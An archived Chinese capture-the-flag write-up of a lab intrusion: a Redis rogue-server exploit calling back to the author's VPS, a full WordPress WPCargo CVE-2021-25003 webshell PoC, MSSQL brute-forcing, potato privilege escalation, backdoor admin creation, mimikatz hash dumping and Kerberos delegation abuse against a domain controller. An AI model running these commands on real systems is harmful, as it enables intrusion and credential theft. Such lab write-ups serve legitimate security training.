---
title: 春秋云镜-Brute4Road
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2024/08/31/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Brute4Road
published_at: '2024-08-31'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:f117cc243eb12e2f7b8a453954227226167f571515af70adf003960e1c962402
---

> **原文标题**：春秋云镜-Brute4Road
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2024/08/31/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Brute4Road>
> **发布日期**：2024-08-31 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

靶场练习

## flag01

fscan开扫

```powershell
start infoscan
39.99.233.253:80 open
39.99.233.253:22 open
39.99.233.253:6379 open
39.99.233.253:21 open
[*] alive ports len is: 4
start vulscan
[*] WebTitle http://39.99.233.253      code:200 len:4833   title:Welcome to CentOS
[+] ftp 39.99.233.253:21:anonymous
   [->]pub
[+] Redis 39.99.233.253:6379 unauthorized file:/usr/local/redis/db/dump.rdb
```

发现redis未授权。尝试过后发现能打redis主从复制。环境好容易崩，心累。

```
python3 redis-rogue-server.py --rhost 47.92.212.201 --lhost 156.238.233.55
```

![image-20240831151541135](./images/01.webp)

反弹上去后发现存在suid权限的命令。（发现ip变了是正常的，因为环境总打坏掉，所以开了很多次靶机。

![image-20240831151307400](./images/02.webp)

```bash
base64 '/home/redis/flag/flag01'
```

![image-20240831183648578](./images/03.png)

`flag01: flag{7da2e394-ecd8-49a5-b29e-35f03d0e6a3f}`

## flag02

查看网络连接状况发现内网网段

```
netstat -ano
```

ip懒得遮了。

![image-20240831151912687](./images/04.webp)

在vps上开个web服务，受害主机下载fscan,以及代理软件

```
python3 -m http.server 2333
```

```
wget http://156.238.55:2333/fscan
wget http://156.238.233.55:2333/agent_linux_x64
```

![image-20240831155418115](./images/05.webp)

```
./fscan -h 172.22.2.7/24 -o fffffilm.txt
```

扫描结果

```bash
172.22.2.3:88 open
172.22.2.16:1433 open
172.22.2.34:139 open
172.22.2.16:139 open
172.22.2.34:135 open
172.22.2.3:139 open
172.22.2.16:135 open
172.22.2.3:135 open
172.22.2.16:80 open
172.22.2.18:80 open
172.22.2.18:22 open
172.22.2.7:80 open
172.22.2.7:22 open
172.22.2.7:21 open
172.22.2.7:6379 open
172.22.2.16:445 open
172.22.2.18:445 open
172.22.2.34:445 open
172.22.2.3:445 open
172.22.2.18:139 open
[*] NetInfo
[*]172.22.2.16
   [->]MSSQLSERVER
   [->]172.22.2.16
[*] NetInfo
[*]172.22.2.3
   [->]DC
   [->]172.22.2.3
[*] NetInfo
[*]172.22.2.34
   [->]CLIENT01
   [->]172.22.2.34
[*] NetBios 172.22.2.34     XIAORANG\CLIENT01
[*] OsInfo 172.22.2.3   (Windows Server 2016 Datacenter 14393)
[*] NetBios 172.22.2.3      [+] DC:DC.xiaorang.lab               Windows Server 2016 Datacenter 14393
[*] WebTitle http://172.22.2.16        code:404 len:315    title:Not Found
[*] WebTitle http://172.22.2.7         code:200 len:4833   title:Welcome to CentOS
[*] NetBios 172.22.2.16     MSSQLSERVER.xiaorang.lab            Windows Server 2016 Datacenter 14393
[*] OsInfo 172.22.2.16  (Windows Server 2016 Datacenter 14393)
[*] NetBios 172.22.2.18     WORKGROUP\UBUNTU-WEB02
[+] ftp 172.22.2.7:21:anonymous
   [->]pub
[*] WebTitle http://172.22.2.18        code:200 len:57738  title:又一个WordPress站点
```

整理一下目标与思路

```
172.22.2.7  完成
172.22.2.18 WordPress站点
172.22.2.3  DC
172.22.2.16 MSSQLSERVER
172.22.2.34 远程桌面服务未启用 NLA 的主机
```

发现一个wordpress，先wpscan扫一下

```bash
proxychains wpscan --url http://172.22.2.18
```

扫出来一个这个

![image-20240831160002164](./images/06.webp)

利用WordPress WPCargo Track CVE-2021-25003写木马

官方POC

```python
import sys
import binascii
import requests

# This is a magic string that when treated as pixels and compressed using the png
# algorithm, will cause <?=$_GET[1]($_POST[2]);?> to be written to the png file
payload = '2f49cf97546f2c24152b216712546f112e29152b1967226b6f5f50'

def encode_character_code(c: int):
    return '{:08b}'.format(c).replace('0', 'x')

text = ''.join([encode_character_code(c) for c in binascii.unhexlify(payload)])[1:]

destination_url = 'http://172.22.2.18/'
cmd = 'ls'

# With 1/11 scale, '1's will be encoded as single white pixels, 'x's as single black pixels.
requests.get(
    f"{destination_url}wp-content/plugins/wpcargo/includes/barcode.php?text={text}&sizefactor=.090909090909&size=1&filepath=/var/www/html/webshell.php"
)

# We have uploaded a webshell - now let's use it to execute a command.
print(requests.post(
    f"{destination_url}webshell.php?1=system", data={"2": cmd}
).content.decode('ascii', 'ignore'))
```

成功执行命令。

```
proxychains python3 poc.py
```

![image-20240831160111142](./images/07.webp)

蚁剑连一下。

![image-20240831160432751](./images/08.webp)

发现了数据库配置信息。

![image-20240831160459595](./images/09.webp)

数据库里面找到flag02

![image-20240831160619645](./images/10.webp)

`flag02：flag{c757e423-eb44-459c-9c63-7625009910d8}`

## flag03

数据库里面发现大量密码

![image-20240831161712343](./images/11.webp)

导出为一个字典。MSSQLSERVER的1433端口是开发的，我们对它进行爆破。

```
.\fscan -h 172.22.16 -m mssql -pwdf password.txt -userf user.txt
```

![image-20240831173812363](./images/12.webp)

用mdut拿到低权限。

![image-20240831172353068](./images/13.webp)

土豆提权。

```
C:/Users/Public/SweetPotato.exe -a "whoami"
```

![image-20240831172909078](./images/14.webp)

加个用户进去

```
net user fffffilm Password@973 /add
net localgroup administrators fffffilm /add
REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f
```

远程连接读取flag

![image-20240831173200903](./images/15.png)

`flag03: flag{86d41af7-8da6-4905-bda8-06c06dca3a90}`

## flag04

发现域环境

![image-20240831182652722](./images/16.webp)

本来想上一个[BloodHound](https://xz.aliyun.com/t/14499)收集信息的，但是一开始下的版本有点问题，跑不出结果，后来想尝试的时候。环境又出问题了，再打一遍好累啊，等下一次有好一点的环境再尝试吧。这里偷了两张[hony师傅](https://h0ny.github.io/posts/Brute4Road-%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83/#kerberos-constrained-delegation)的图

MSSQLSERVER.XIAORANG.LAB 具有对计算机 DC.XIAORANG.LAB 的约束委派权限

![8cf25f8d6ded0176](./images/17.webp)

![65ce38d32c4c0fa1](./images/18.webp)

抓取哈希

```
privilege::debug
sekurlsa::logonpasswords
```

找到这个

![image-20240831194405396](./images/19.webp)

```
msv :
        [00000003] Primary
        * Username : MSSQLSERVER$
        * Domain   : XIAORANG
        * NTLM     : cea3e66a2715c71423e7d3f0ff6cd352
        * SHA1     : 6de4e8f192569bbc44ae94f273870635ae878094
```

一开始想用Rubeus打的，但是跑的时候说.net版本不对，就直接换了一个方法了。

```
.\Rubeus.exe asktgt /user:MSSQLSERVER$ /rc4:cea3e66a2715c71423e7d3f0ff6cd352 /domain:xiaorang.lab /dc:DC.xiaorang.lab /nowrap > 1.txt
```

**法二**

用mimikatz导出MSSQLSERVER的票据

```
privilege::debug
sekurlsa::tickets /export
```

![image-20240831195338145](./images/20.webp)

接着用kekeo请求服务票据

```
tgs::s4u /tgt:[0;3e4][email protected] /user:[email protected] /service:cifs/DC.XIAORANG.LAB
```

![image-20240831195528693](./images/21.webp)

打ptt票据传递

```
mimikatz.exe "kerberos::ptt [email protected]@[email protected]" "exit"
```

读取flag

```
type \\DC.xiaorang.lab\C$\Users\Administrator\flag\flag04.txt
```

![image-20240831195734289](./images/22.webp)

`flag04: flag{fe128b9c-f5ab-4fab-8629-676341a5d925}`
